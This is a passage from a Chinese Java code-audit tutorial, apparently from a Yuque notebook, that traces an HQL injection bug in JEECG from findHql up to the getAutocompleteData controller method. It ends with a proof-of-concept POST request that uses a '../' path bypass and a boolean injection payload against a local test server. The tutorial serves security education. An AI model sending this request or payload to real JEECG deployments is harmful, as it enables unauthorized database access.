文件路径: ./jeecg/src/main/java/org/jeecgframework/core/common/dao/impl/CommonDao.java
可以发现CommonDao.java继承了GenericBaseCommonDao.java
继续搜索查看谁使用了CommonDao.java
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679281783417-7831c3ae-c664-4c40-8d0c-232036216909.png)

```plain
搜索: CommonDao;
可以看到一共超过八处匹配,涉及五个文件
这里就只分析CommonServiceImpl.java这个文件了,因为这个名字一看就感觉很通用
```

```plain
文件路径: ./jeecg/src/main/java/org/jeecgframework/core/common/service/impl/CommonServiceImpl.java
这个CommonServiceImpl.java中的setCommonDao()方法使用了@Resource注解,进行了自动赋值
继续搜索查看谁使用了CommonServiceImpl.java
```

```plain
如果不懂@Resource注解作用的话,可以通过下面的文章进行学习
文章路径: Java Web基础->Spring->Spring 基于注解的配置,里面的“@Resource”章节
访问链接: https://www.yuque.com/pmiaowu/gpy1q8/ibw19z
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679288491353-036d4473-f01c-4166-8b38-06e53fb3dea9.png)

```plain
搜索: extends CommonServiceImpl
可以看到一共有四十八处匹配,涉及四十八个文件
也就是说所有继承了CommonServiceImpl.java的子类,并且调用了findHql()方法的代码,就有可能有注入

简单的说,全局搜索一下findHql()方法,只要是字符串拼接并且外部可控就可能有注入
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679283744437-be60473d-c347-48a1-bf82-d7f1032d4e75.png)

```plain
为了流程的完整性,这里继续向上跟进,找一个CommonServiceImpl的子类,走完全程
比如: SystemServiceImpl.java

文件路径: ./jeecg/src/main/java/org/jeecgframework/web/system/service/impl/SystemServiceImpl.java
SystemServiceImpl.java使用了@Service注解,所以搜索谁使用了systemService即可
```

```plain
如果不懂@Service注解作用的话,可以通过下面的文章进行学习
文章路径: Java Web基础->Spring->Spring 基于注解的配置,里面的“用于创建对象的注解标签-用法与例子”章节
访问链接: https://www.yuque.com/pmiaowu/gpy1q8/ibw19z
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679283744437-be60473d-c347-48a1-bf82-d7f1032d4e75.png)

```plain
搜索: systemService
可以看到一共超过一百处匹配,涉及九个文件
查看到有Controller使用systemService,那就没必要在继续向上追踪了
这里就跟进JeecgFormDemoController.java
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679287052827-031a0b95-ed4e-4d56-b443-78d697167ae5.png)

```plain
文件路径: ./jeecg/src/main/java/com/jeecg/demo/controller/JeecgFormDemoController.java
问题方法: getAutocompleteData
问题代码: systemService.findHql
可以看得出来,并无过滤,并且字符串拼接并且外部可控,所以有注入
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679288224352-67e1fe95-f384-4c45-ae86-3d38cd3dbddf.png)

### 0x04.6.3 漏洞挖掘思路二
```plain
搜索: org.hibernate.Session;
可以看到一共有六处匹配,涉及六个文件
跟进GenericBaseCommonDao.java
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679281418375-2836cbc6-8f90-4d1b-95de-196221d1266a.png)

```plain
文件路径: ./jeecg/src/main/java/org/jeecgframework/core/common/dao/impl/GenericBaseCommonDao.java
问题方法: findHql
通过查看这个方法的代码,发现它调用了createQuery(...)
而这个createQuery(...)方法,如果是字符串拼接并且外部可控的话,那么就会产生SQL注入漏洞
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679279439899-5c7c0755-3346-4ba4-91f6-0f00f86727e3.png)

```plain
全局搜索一下findHql()方法,只要是字符串拼接并且外部可控就可能有注入
搜索: .findHql(
可以看到一共超过一百处匹配,涉及三十一个文件
这里就只分析JeecgFormDemoController.java这个文件了
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679293359758-4fbbfceb-887c-41e5-86ea-91c0a672e7b7.png)

```plain
文件路径: ./jeecg/src/main/java/com/jeecg/demo/controller/JeecgFormDemoController.java
问题方法: getAutocompleteData
问题代码: systemService.findHql
可以通过下面简单的流程跟踪中看得出来,并无过滤,并且字符串拼接并且外部可控,所以有注入
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679293875001-f2ad71b8-3aa4-4cb3-9a3c-07e2366c23b4.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679293776164-a8bbc3a4-6652-4f83-b79b-6d909e4043e0.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679293956060-83eca7b8-4d6f-42eb-8f70-9aa65b1f767e.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679294000871-5ec50789-aedc-4abd-9f8c-fedbb5ee4771.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679294056864-2a32a252-0457-4334-86d3-2805bc790455.png)

### 0x04.6.4 漏洞测试
```plain
漏洞数据包:
POST /jeecg_war/rest/tokens/../../jeecgFormDemoController.do?getAutocompleteData HTTP/1.1
Host: 127.0.0.1:8088
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Connection: close
Content-Type: application/x-www-form-urlencoded
Content-Length: 2

q='and '1'like'1
```

![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679294230583-3e32fc15-8e8d-4ce8-a6a8-fe9b69d16cb3.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679294269562-46e2aa2f-bd28-4d7f-a7c3-5a6a51e2ec2d.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679294293586-bfa71bcd-9d92-46ad-bb0b-d8a39ba845e0.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679294349108-878c6b8f-24f6-4f65-b08a-8bbbc5837a61.png)![](https://cdn.nlark.com/yuque/0/2023/png/297422/1679294366172-c3d72c41-689f-4691-b3cd-53561132fa53.png)

# 0x05 小结
```plain
这个JEECG漏洞很多,我这里就只列出我感觉比较有学习意义的漏洞出来
读者们如果跟着复现并理解了的话,那么基本上Java代码审计就算是入门了
希望读者们可以举一反三,以后审计其它源码的时候,根据这套源码的挖掘思路,挖掘出更多的漏洞
```
